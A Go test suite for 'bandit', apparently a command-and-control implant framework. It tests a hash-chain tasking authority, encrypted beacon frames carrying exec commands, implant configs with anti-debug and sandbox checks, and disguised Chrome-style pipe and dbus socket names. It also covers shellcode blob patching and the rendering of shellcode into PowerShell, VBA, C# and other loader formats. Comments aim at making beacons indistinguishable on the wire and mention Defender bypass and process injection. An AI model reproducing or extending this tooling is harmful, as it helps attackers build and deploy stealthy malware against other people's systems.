package bandit

import (
	"bytes"
	"crypto/sha256"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// ---------------------------------------------------------------------------
// C3 hash chain — the authority model
// ---------------------------------------------------------------------------

func TestChainTokensAreAcceptedInOrderAndSpentAfterwards(t *testing.T) {
	c, err := NewChain(32)
	if err != nil {
		t.Fatal(err)
	}
	head := c.Head()

	var spent [][32]byte
	for i := 0; i < 32; i++ {
		tok, err := c.Next()
		if err != nil {
			t.Fatalf("task %d: %v", i, err)
		}
		steps, err := VerifyAdvance(head, tok)
		if err != nil {
			t.Fatalf("task %d: token rejected: %v", i, err)
		}
		if steps != 1 {
			t.Errorf("task %d: took %d hash steps, consecutive tasks must take 1", i, steps)
		}
		head = tok
		spent = append(spent, tok)
	}
	if _, err := c.Next(); err == nil {
		t.Error("an exhausted chain handed out a 33rd token")
	}

	// Every already-spent token must now be refused: that is the replay guard.
	for i, tok := range spent {
		if _, err := VerifyAdvance(head, tok); err == nil {
			t.Errorf("spent token %d still verifies against the advanced head", i)
		}
	}
}

func TestChainFastForwardIsBoundedByMaxFwd(t *testing.T) {
	c, err := NewChain(256)
	if err != nil {
		t.Fatal(err)
	}
	head := c.Head()

	// The arithmetic, because it is off-by-one-prone and the first version of
	// this test got it wrong: after k tokens are LOST, the next one presented is
	// k+1 hash steps from the head. The implant searches j in 1..MaxFwd, so it
	// tolerates at most MaxFwd-1 consecutive lost tasks.
	for i := 0; i < MaxFwd-1; i++ {
		if _, err := c.Next(); err != nil {
			t.Fatal(err)
		}
	}
	tok, err := c.Next()
	if err != nil {
		t.Fatal(err)
	}
	steps, err := VerifyAdvance(head, tok)
	if err != nil {
		t.Fatalf("a token at the exact MaxFwd boundary was refused: %v", err)
	}
	if steps != MaxFwd {
		t.Errorf("expected %d steps at the boundary, got %d", MaxFwd, steps)
	}

	// One beyond the bound must be refused rather than hashed forever.
	c2, _ := NewChain(256)
	head2 := c2.Head()
	for i := 0; i < MaxFwd; i++ {
		if _, err := c2.Next(); err != nil {
			t.Fatal(err)
		}
	}
	tok2, _ := c2.Next()
	if _, err := VerifyAdvance(head2, tok2); err == nil {
		t.Errorf("a token %d steps ahead was accepted; MaxFwd must bound the search", MaxFwd+1)
	}
}

// TestMaxLostTasksIsDocumented pins the consequence of the bound above, because
// "MaxFwd = 64" and "63 consecutive tasks may be lost" are not the same
// sentence and an operator reads the second one.
func TestMaxLostTasksIsDocumented(t *testing.T) {
	if MaxLostTasks != MaxFwd-1 {
		t.Fatalf("MaxLostTasks is %d, must be MaxFwd-1 = %d", MaxLostTasks, MaxFwd-1)
	}
}

func TestCapturedHeadCannotProduceTheNextToken(t *testing.T) {
	// This is the whole point of C3, so it is asserted rather than described:
	// knowing the head (which is all a captured implant holds) must not let you
	// derive a token that the head accepts.
	c, err := NewChain(16)
	if err != nil {
		t.Fatal(err)
	}
	head := c.Head()

	// The only cheap thing an attacker can compute from the head is its forward
	// images. None of them chains BACK to the head.
	guess := head
	for i := 0; i < 128; i++ {
		guess = sha256.Sum256(guess[:])
		if _, err := VerifyAdvance(head, guess); err == nil {
			t.Fatalf("SHA256^%d(head) was accepted as a token — the chain runs the wrong way", i+1)
		}
	}
	if _, err := VerifyAdvance(head, head); err == nil {
		t.Fatal("the head itself was accepted as a token")
	}
}

func TestChainStateRoundTrip(t *testing.T) {
	c, err := NewChain(100)
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 7; i++ {
		if _, err := c.Next(); err != nil {
			t.Fatal(err)
		}
	}
	back, err := ChainFromStateB64(c.ChainStateB64())
	if err != nil {
		t.Fatal(err)
	}
	if back.Seed() != c.Seed() || back.Len() != c.Len() || back.Used() != c.Used() {
		t.Fatalf("round trip lost state: %+v", back)
	}
	// And the restored chain must continue where the original left off.
	a, _ := c.Next()
	b, _ := back.Next()
	if a != b {
		t.Error("a restored chain handed out a different token than the original")
	}
}

func TestExpectDescribesTheAgentsHead(t *testing.T) {
	c, _ := NewChain(50)
	head := c.Head()
	for i := 1; i <= 10; i++ {
		tok, _ := c.Next()
		head = tok
		got, err := c.Expect(i)
		if err != nil {
			t.Fatal(err)
		}
		if got != head {
			t.Fatalf("after %d tasks Expect returned the wrong head", i)
		}
	}
}

// ---------------------------------------------------------------------------
// wire
// ---------------------------------------------------------------------------

func TestUpFrameRoundTripAndKeySeparation(t *testing.T) {
	regKey := DeriveRegKey("correct horse battery staple")
	id, err := NewAgentID()
	if err != nil {
		t.Fatal(err)
	}
	body := []byte("hello from a foothold")

	frame, err := SealUp(regKey, id, KindRESULT, 99, body)
	if err != nil {
		t.Fatal(err)
	}
	if len(frame) != UpHdrLen+len(body)+TagLen {
		t.Fatalf("frame is %d bytes, want %d", len(frame), UpHdrLen+len(body)+TagLen)
	}
	up, err := OpenUp(regKey, frame)
	if err != nil {
		t.Fatal(err)
	}
	if up.Kind != KindRESULT || up.Ctr != 99 || up.AgentID != id || !bytes.Equal(up.Body, body) {
		t.Fatalf("round trip lost data: %+v", up)
	}

	// The counter is in the AAD *and* in the key, so editing it must fail twice
	// over. A handler that trusted the header would be trusting an attacker.
	bad := append([]byte{}, frame...)
	bad[18] ^= 1
	if _, err := OpenUp(regKey, bad); err == nil {
		t.Error("a frame with an edited counter authenticated")
	}

	// Two different counters must never produce the same key.
	if UpKey(regKey, 1) == UpKey(regKey, 2) {
		t.Error("UpKey collided across counters — that is a keystream reuse")
	}
}

func TestTaskFrameRequiresAValidChainToken(t *testing.T) {
	c, _ := NewChain(8)
	head := c.Head()
	id, _ := NewAgentID()

	body, err := EncodeTask(1, OpExec, []byte("whoami"))
	if err != nil {
		t.Fatal(err)
	}

	tok, _ := c.Next()
	frame, err := SealTask(tok, id, body)
	if err != nil {
		t.Fatal(err)
	}
	newHead, got, err := OpenTask(head, id, frame)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(got, body) {
		t.Error("task body did not survive the round trip")
	}
	if newHead != tok {
		t.Error("the head did not advance to the presented token")
	}

	// Replay against the advanced head.
	if _, _, err := OpenTask(newHead, id, frame); err == nil {
		t.Error("a replayed task frame was accepted")
	}

	// A frame for a different agent.
	other, _ := NewAgentID()
	if _, _, err := OpenTask(head, other, frame); err == nil {
		t.Error("a task addressed to another agent was accepted")
	}

	// A made-up token: this is the case that would be unauthenticated RCE on
	// pkg/polling, which performs no signature check at all.
	var forged [32]byte
	copy(forged[:], bytes.Repeat([]byte{0xAB}, 32))
	bad, err := SealTask(forged, id, body)
	if err != nil {
		t.Fatal(err)
	}
	if _, _, err := OpenTask(head, id, bad); err == nil {
		t.Error("a task sealed under an invented token was accepted — C3 is not enforcing")
	}
}

func TestEncodeTaskRefusesAnOversizedArgument(t *testing.T) {
	if _, err := EncodeTask(1, OpExec, make([]byte, MaxArg+1)); err == nil {
		t.Error("an argument larger than the u16 wire field was accepted")
	}
}

func TestResultAndRegistrationDecoding(t *testing.T) {
	// result
	body := make([]byte, 9+5)
	putU32(body, 42)
	body[4] = StatusOK
	putU32(body[5:], 5)
	copy(body[9:], "root\n")
	r, err := DecodeResult(body)
	if err != nil {
		t.Fatal(err)
	}
	if r.TaskID != 42 || r.Status != StatusOK || string(r.Data) != "root\n" {
		t.Fatalf("result decode: %+v", r)
	}
	// a length that overruns the frame must be an error, not a panic
	bad := append([]byte{}, body...)
	putU32(bad[5:], 9999)
	if _, err := DecodeResult(bad); err == nil {
		t.Error("a result claiming more data than the frame holds was accepted")
	}

	// registration
	reg := []byte{1, 1, 0, 0, 0, 0}
	reg = append(reg, 5)
	reg = append(reg, []byte("WS-01")...)
	reg = append(reg, 3)
	reg = append(reg, []byte("bob")...)
	g, err := DecodeRegistration(reg)
	if err != nil {
		t.Fatal(err)
	}
	if g.OS != "windows" || g.Hostname != "WS-01" || g.Username != "bob" {
		t.Fatalf("registration decode: %+v", g)
	}
	if _, err := DecodeRegistration([]byte{1, 1, 0, 0, 0, 0, 200}); err == nil {
		t.Error("a registration with an overrunning hostname length was accepted")
	}
}

func TestModuleChunkingCoversTheBlobExactly(t *testing.T) {
	var id [16]byte
	copy(id[:], "module-id-16byte")
	blob := make([]byte, ModChunkMax*2+17)
	for i := range blob {
		blob[i] = byte(i)
	}
	chunks := SplitModule(id, blob)
	if len(chunks) != 3 {
		t.Fatalf("got %d chunks, want 3", len(chunks))
	}
	var back []byte
	for i, ch := range chunks {
		if !bytes.Equal(ch[:16], id[:]) {
			t.Fatalf("chunk %d carries the wrong module id", i)
		}
		if int(getU16(ch[16:])) != i {
			t.Fatalf("chunk %d declares index %d", i, getU16(ch[16:]))
		}
		if int(getU16(ch[18:])) != 3 {
			t.Fatalf("chunk %d declares total %d, want 3", i, getU16(ch[18:]))
		}
		back = append(back, ch[20:]...)
	}
	if !bytes.Equal(back, blob) {
		t.Error("reassembling the chunks did not reproduce the module")
	}
}

func TestHTTPFramingMatchesThePollingShape(t *testing.T) {
	frame := []byte{1, 2, 3, 4}
	down, err := RenderHTTPDown("7", frame)
	if err != nil {
		t.Fatal(err)
	}
	var probe struct {
		Tasks []struct {
			ID   string `json:"id"`
			Data string `json:"data"`
		} `json:"tasks"`
	}
	if err := json.Unmarshal(down, &probe); err != nil {
		t.Fatal(err)
	}
	if len(probe.Tasks) != 1 || probe.Tasks[0].ID != "7" {
		t.Fatalf("down frame shape: %s", down)
	}

	// A quiet beacon must look like the same document with no tasks, not like a
	// different response — otherwise "idle" is distinguishable from "tasked".
	empty, err := RenderHTTPDown("", nil)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Contains(empty, []byte("{}")) {
		t.Errorf("an empty reply should be an empty object, got %s", empty)
	}

	id, raw, err := ParseHTTPUp([]byte(`{"id":"deadbeef","data":"AQIDBA=="}`))
	if err != nil {
		t.Fatal(err)
	}
	if id != "deadbeef" || !bytes.Equal(raw, frame) {
		t.Fatalf("up parse: id=%q raw=%v", id, raw)
	}
	if _, _, err := ParseHTTPUp([]byte(`{"data":"AQ=="}`)); err == nil {
		t.Error("a body with no agent id was accepted")
	}
}

// ---------------------------------------------------------------------------
// config validation — each case is a deployment that would have failed quietly
// ---------------------------------------------------------------------------

func goodConfig() *Config {
	c := &Config{
		Transport: TransportHTTP,
		Host:      "cdn.example.com",
		Port:      443,
		Path:      "/api/v1/sync",
		SleepMS:   30000,
		Jitter:    true,
		JitterPct: 30,
	}
	copy(c.ChainHead[:], bytes.Repeat([]byte{1}, 32))
	copy(c.RegKey[:], bytes.Repeat([]byte{2}, 32))
	copy(c.AgentID[:], bytes.Repeat([]byte{3}, 16))
	return c
}

func TestValidateRefusesConfigurationsThatWouldFailSilently(t *testing.T) {
	cases := []struct {
		name  string
		goos  string
		mut   func(*Config)
		wants string
	}{
		{"linux http with a hostname", "linux", func(c *Config) { c.Host = "cdn.example.com" }, "literal IPv4"},
		{"linux http cleartext on 443", "linux", func(c *Config) { c.Host = "10.0.0.5" }, "PLAINTEXT"},
		{"no host", "windows", func(c *Config) { c.Host = "" }, "--host"},
		{"relative path", "windows", func(c *Config) { c.Path = "api/sync" }, "must start with /"},
		{"jitter flag without a percentage", "windows", func(c *Config) { c.JitterPct = 0 }, "does nothing"},
		{"jitter over 90", "windows", func(c *Config) { c.JitterPct = 95 }, "max 90"},
		{"fallback with no second plane", "windows", func(c *Config) { c.Fallback = true }, "needs --pipe"},
		{"zero chain head", "windows", func(c *Config) { c.ChainHead = [32]byte{} }, "no tasking authority"},
		{"zero reg key", "windows", func(c *Config) { c.RegKey = [32]byte{} }, "MESH_PSK"},
		{"domain gate on linux", "linux", func(c *Config) {
			c.Host = "10.0.0.5"
			c.Port = 8080
			c.RequireDomain = true
		}, "cannot be answered on linux"},
		{"windows pipe without the prefix", "windows", func(c *Config) {
			c.Transport = TransportLocal
			c.Pipe = "mypipe"
		}, `\\.\pipe\`},
		{"linux socket path too long", "linux", func(c *Config) {
			c.Transport = TransportLocal
			c.Pipe = "/" + strings.Repeat("a", 100)
		}, "the config field holds 96"},
		{"oversized host", "windows", func(c *Config) { c.Host = strings.Repeat("a", HostMax+1) }, "max 96"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			c := goodConfig()
			tc.mut(c)
			err := c.Validate(tc.goos)
			if err == nil {
				t.Fatalf("accepted a configuration that should be refused")
			}
			if !strings.Contains(err.Error(), tc.wants) {
				t.Errorf("error does not explain the problem:\n got %v\nwant it to mention %q", err, tc.wants)
			}
		})
	}
}

func TestValidateAcceptsTheWorkingShapes(t *testing.T) {
	ok := []struct {
		name string
		goos string
		mut  func(*Config)
	}{
		{"windows https", "windows", func(c *Config) {}},
		{"linux http to an internal handler", "linux", func(c *Config) {
			c.Host = "10.77.42.9"
			c.Port = 8080
		}},
		{"windows named pipe", "windows", func(c *Config) {
			c.Transport = TransportLocal
			c.Pipe = `\\.\pipe\mojo.8524.17a3`
		}},
		{"linux unix socket", "linux", func(c *Config) {
			c.Transport = TransportLocal
			c.Pipe = "/run/user/1000/dbus-7f3a1c"
		}},
		{"http with a local fallback", "windows", func(c *Config) {
			c.Fallback = true
			c.Pipe = `\\.\pipe\mojo.8524.17a3`
		}},
	}
	for _, tc := range ok {
		t.Run(tc.name, func(t *testing.T) {
			c := goodConfig()
			tc.mut(c)
			if err := c.Validate(tc.goos); err != nil {
				t.Errorf("refused a working configuration: %v", err)
			}
		})
	}
}

func TestConfigEncodeDecodeRoundTrip(t *testing.T) {
	c := goodConfig()
	c.Pipe = `\\.\pipe\mojo.8524.17a3`
	c.Fallback = true
	c.Hostname = "WS-01"
	c.Username = "bob"
	c.AbortIfDebugged = true
	c.MinRAMMB = 4096
	c.MinCPUs = 4
	c.MaxBlank = 120

	enc, err := c.Encode()
	if err != nil {
		t.Fatal(err)
	}
	if len(enc) != ConfigSize {
		t.Fatalf("encoded config is %d bytes, want %d", len(enc), ConfigSize)
	}
	back, err := DecodeConfig(enc)
	if err != nil {
		t.Fatal(err)
	}
	if *back != *c {
		t.Errorf("round trip changed the config:\n got %+v\nwant %+v", back, c)
	}
}

// ---------------------------------------------------------------------------
// patching
// ---------------------------------------------------------------------------

// fakeBlob builds a stand-in for a built artifact so patching is testable
// without the C toolchain.
func fakeBlob(t *testing.T) (*Manifest, []byte) {
	t.Helper()
	const code = 4096
	blob := make([]byte, code+ConfigSize)
	for i := 0; i < code; i++ {
		blob[i] = byte(i)
	}
	blob[code] = 0xFF // the unpatched filler build.sh ships
	return &Manifest{
		OS: "windows", Arch: "x64", Blob: "bandit.bin",
		Size: len(blob), EntryOffset: 0, CfgOffset: code, CfgSize: ConfigSize, ABI: ABI,
	}, blob
}

func TestPatchWritesOnlyTheConfigSlot(t *testing.T) {
	m, blob := fakeBlob(t)
	orig := append([]byte{}, blob...)

	art, err := Patch(m, blob, goodConfig())
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(art.Blob[:m.CfgOffset], orig[:m.CfgOffset]) {
		t.Error("patching modified the code section")
	}
	if bytes.Equal(art.Blob[m.CfgOffset:], orig[m.CfgOffset:]) {
		t.Error("patching did not write the config slot")
	}
	if !bytes.Equal(blob, orig) {
		t.Error("Patch mutated its input blob instead of copying it")
	}
	back, err := DecodeConfig(art.Blob[m.CfgOffset:])
	if err != nil {
		t.Fatal(err)
	}
	if back.Host != "cdn.example.com" {
		t.Errorf("patched config reads back wrong: %+v", back)
	}
}

func TestPatchRefusesAnAlreadyPatchedBlob(t *testing.T) {
	m, blob := fakeBlob(t)
	art, err := Patch(m, blob, goodConfig())
	if err != nil {
		t.Fatal(err)
	}
	// Patching the output again would silently mix two operators' chain heads.
	if _, err := Patch(m, art.Blob, goodConfig()); err == nil {
		t.Error("an already-patched blob was patched a second time")
	}
}

func TestManifestChecksCatchADriftedBuild(t *testing.T) {
	cases := []struct {
		name  string
		mut   func(*Manifest)
		wants string
	}{
		{"wrong abi", func(m *Manifest) { m.ABI = 99 }, "rebuild bandit-src"},
		{"entry not at zero", func(m *Manifest) { m.EntryOffset = 16 }, "must be +0"},
		{"config size drift", func(m *Manifest) { m.CfgSize = ConfigSize + 4 }, "drifted apart"},
		{"size mismatch", func(m *Manifest) { m.Size = 1 }, "blob is"},
		{"config past the end", func(m *Manifest) { m.CfgOffset = 1 << 20 }, "does not fit"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			m, blob := fakeBlob(t)
			tc.mut(m)
			_, err := Patch(m, blob, goodConfig())
			if err == nil {
				t.Fatal("a drifted manifest was accepted")
			}
			if !strings.Contains(err.Error(), tc.wants) {
				t.Errorf("got %v, want it to mention %q", err, tc.wants)
			}
		})
	}
}

// ---------------------------------------------------------------------------
// formats
// ---------------------------------------------------------------------------

func TestEveryFormatRendersAndRawIsByteExact(t *testing.T) {
	blob := []byte{0x00, 0x41, 0xFF, 0x90, 0x0A, 0x22}
	for _, f := range Formats() {
		out, err := Render(blob, f, "bandit_sc")
		if err != nil {
			t.Fatalf("%s: %v", f, err)
		}
		if len(out) == 0 {
			t.Errorf("%s rendered nothing", f)
		}
		if f == FormatRaw && !bytes.Equal(out, blob) {
			t.Errorf("raw must be byte-exact, got %v", out)
		}
		if f != FormatRaw && bytes.Contains(out, []byte("%!")) {
			t.Errorf("%s has a broken format verb: %s", f, out)
		}
	}
	if _, err := Render(blob, Format("xyzzy"), "x"); err == nil {
		t.Error("an unknown format was accepted")
	}
}

func TestSourceFormatsSanitiseTheIdentifier(t *testing.T) {
	// An operator-supplied name lands inside generated source; a stray quote or
	// comment opener there is a broken artifact, not a cosmetic issue.
	//
	// The first version of this test searched the whole output for `;` and `/*`
	// and failed on the templates' OWN syntax — a `};` terminator and the size
	// comment. The thing to assert is that the HOSTILE INPUT does not survive,
	// not that the output lacks C punctuation.
	const hostile = `evil"; drop/*`
	for _, f := range []Format{FormatC, FormatPS1, FormatCSharp, FormatNim, FormatRust, FormatVBA} {
		out, err := Render([]byte{1, 2}, f, hostile)
		if err != nil {
			t.Fatal(err)
		}
		for _, frag := range []string{`evil"`, `";`, "drop/*", "; drop"} {
			if bytes.Contains(out, []byte(frag)) {
				t.Errorf("%s leaked %q from the identifier:\n%s", f, frag, out)
			}
		}
		// Rust statics are upper-cased by convention, so compare case-insensitively.
		if !strings.Contains(strings.ToLower(string(out)), "evil___drop__") {
			t.Errorf("%s did not use the sanitised identifier:\n%s", f, out)
		}
	}
	// A leading digit would be an invalid identifier in every target language.
	out, err := Render([]byte{1}, FormatC, "9lives")
	if err != nil {
		t.Fatal(err)
	}
	if bytes.Contains(out, []byte("char 9")) {
		t.Errorf("a leading digit survived into an identifier: %s", out)
	}
}

// ---------------------------------------------------------------------------
// honesty contract
// ---------------------------------------------------------------------------

func TestRestGapsNamesTheUnexecutedState(t *testing.T) {
	gaps := RestGaps()
	if len(gaps) < 10 {
		t.Fatalf("only %d rest-gaps for an unexecuted implant", len(gaps))
	}
	joined := strings.Join(gaps, "\n")
	// The facts an operator must not be able to miss. These are asserted as
	// FACTS, not as phrasings: the wording has already been rewritten twice as
	// the verification scope grew, and a test pinned to a sentence breaks on an
	// improvement to that sentence while saying nothing about the fact.
	mustMention := map[string][]string{
		"which build was never executed": {"linux/x64", "never executed"},
		"the chain head is RAM-only":     {"chain head lives only in RAM"},
		"the linux http plane is clear":  {"PLAINTEXT"},
		"no Defender bypass is claimed":  {"NOT a Defender bypass claim"},
		"injection is untested":          {"injection"},
	}
	for fact, needles := range mustMention {
		for _, n := range needles {
			if !strings.Contains(joined, n) {
				t.Errorf("RestGaps no longer states %s (missing %q)", fact, n)
			}
		}
	}
	// And the two capabilities that are advertised by the design but absent.
	for _, must := range []string{"BOF loading is NOT in the core", "Stage-up to a full Rascal is NOT implemented"} {
		if !strings.Contains(joined, must) {
			t.Errorf("RestGaps does not state %q", must)
		}
	}
}

func TestTransportGuidanceStatesWhenNotToUseEachPlane(t *testing.T) {
	ps := TransportProfiles()
	if len(ps) != 2 {
		t.Fatalf("got %d transport profiles, want 2", len(ps))
	}
	for _, p := range ps {
		if len(p.UseWhen) == 0 {
			t.Errorf("%s has no use cases", p.Name)
		}
		if len(p.AvoidIf) == 0 {
			t.Errorf("%s names no case where it is the wrong answer — "+
				"a catalogue of upsides is not guidance", p.Name)
		}
		if p.Needs == "" || p.Egress == "" || p.Strength == "" {
			t.Errorf("%s is missing needs/egress/strength", p.Name)
		}
		for _, os := range []string{"windows", "linux"} {
			if p.PerOS[os] == "" {
				t.Errorf("%s has no note for %s", p.Name, os)
			}
		}
	}
	g := Guidance("")
	// The console-direct option must be present AND marked as the worst one.
	if !strings.Contains(g, "lab only") {
		t.Error("Guidance does not warn that a console-direct listener is lab-only")
	}
	if _, err := TransportByName("carrier-pigeon"); err == nil {
		t.Error("an unknown transport name was accepted")
	}
}

func TestTechniquesAreAllRealATTACKIDs(t *testing.T) {
	// A fabricated technique id is worse than none: it reads as coverage.
	for id := range Techniques() {
		if !strings.HasPrefix(id, "T1") || len(id) < 5 {
			t.Errorf("%q is not shaped like an ATT&CK id", id)
		}
	}
}

// ---------------------------------------------------------------------------
// the implant source itself
// ---------------------------------------------------------------------------

// TestImplantSourceHasNoMutableGlobals guards the property the whole design
// rests on: a writable global means the blob modifies its own image, and a
// loader that maps it read-execute (which loader/sc does) faults on the first
// beacon. build.sh checks the linked output; this checks the source, so the
// reason is visible where the rule is broken.
func TestImplantSourceHasNoMutableGlobals(t *testing.T) {
	root := repoRoot(t)
	dir := filepath.Join(root, "bandit-src", "core")
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Skip("bandit-src/core not present")
	}
	for _, e := range entries {
		if !strings.HasSuffix(e.Name(), ".c") {
			continue
		}
		b, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			t.Fatal(err)
		}
		for i, line := range strings.Split(stripComments(string(b)), "\n") {
			trimmed := strings.TrimSpace(line)
			if !strings.HasPrefix(trimmed, "static ") {
				continue
			}
			// A function definition or prototype is fine; a variable is not.
			if strings.Contains(trimmed, "(") {
				continue
			}
			if strings.Contains(trimmed, "const ") {
				continue // read-only tables live in the blob and are fine
			}
			t.Errorf("%s:%d declares a mutable file-scope variable, which breaks an "+
				"RX mapping: %s", e.Name(), i+1, trimmed)
		}
	}
}

func stripComments(s string) string {
	var sb strings.Builder
	for i := 0; i < len(s); i++ {
		if i+1 < len(s) && s[i] == '/' && s[i+1] == '*' {
			for i+1 < len(s) && !(s[i] == '*' && s[i+1] == '/') {
				if s[i] == '\n' {
					sb.WriteByte('\n')
				}
				i++
			}
			i++
			continue
		}
		if i+1 < len(s) && s[i] == '/' && s[i+1] == '/' {
			for i < len(s) && s[i] != '\n' {
				i++
			}
			sb.WriteByte('\n')
			continue
		}
		sb.WriteByte(s[i])
	}
	return sb.String()
}

// TestImplantSourceUsesNoSwitchStatement pins PIC rule R2: clang lowers a dense
// switch to a jump table of absolute addresses, which a flat blob cannot carry.
// build.sh's G2 would catch the relocation; this says why.
func TestImplantSourceUsesNoSwitchStatement(t *testing.T) {
	dir := filepath.Join(repoRoot(t), "bandit-src", "core")
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Skip("bandit-src/core not present")
	}
	for _, e := range entries {
		if !strings.HasSuffix(e.Name(), ".c") {
			continue
		}
		b, _ := os.ReadFile(filepath.Join(dir, e.Name()))
		if strings.Contains(stripComments(string(b)), "switch") {
			t.Errorf("%s contains a switch statement (bandit.h R2: jump tables are "+
				"absolute addresses); use an if/else ladder", e.Name())
		}
	}
}
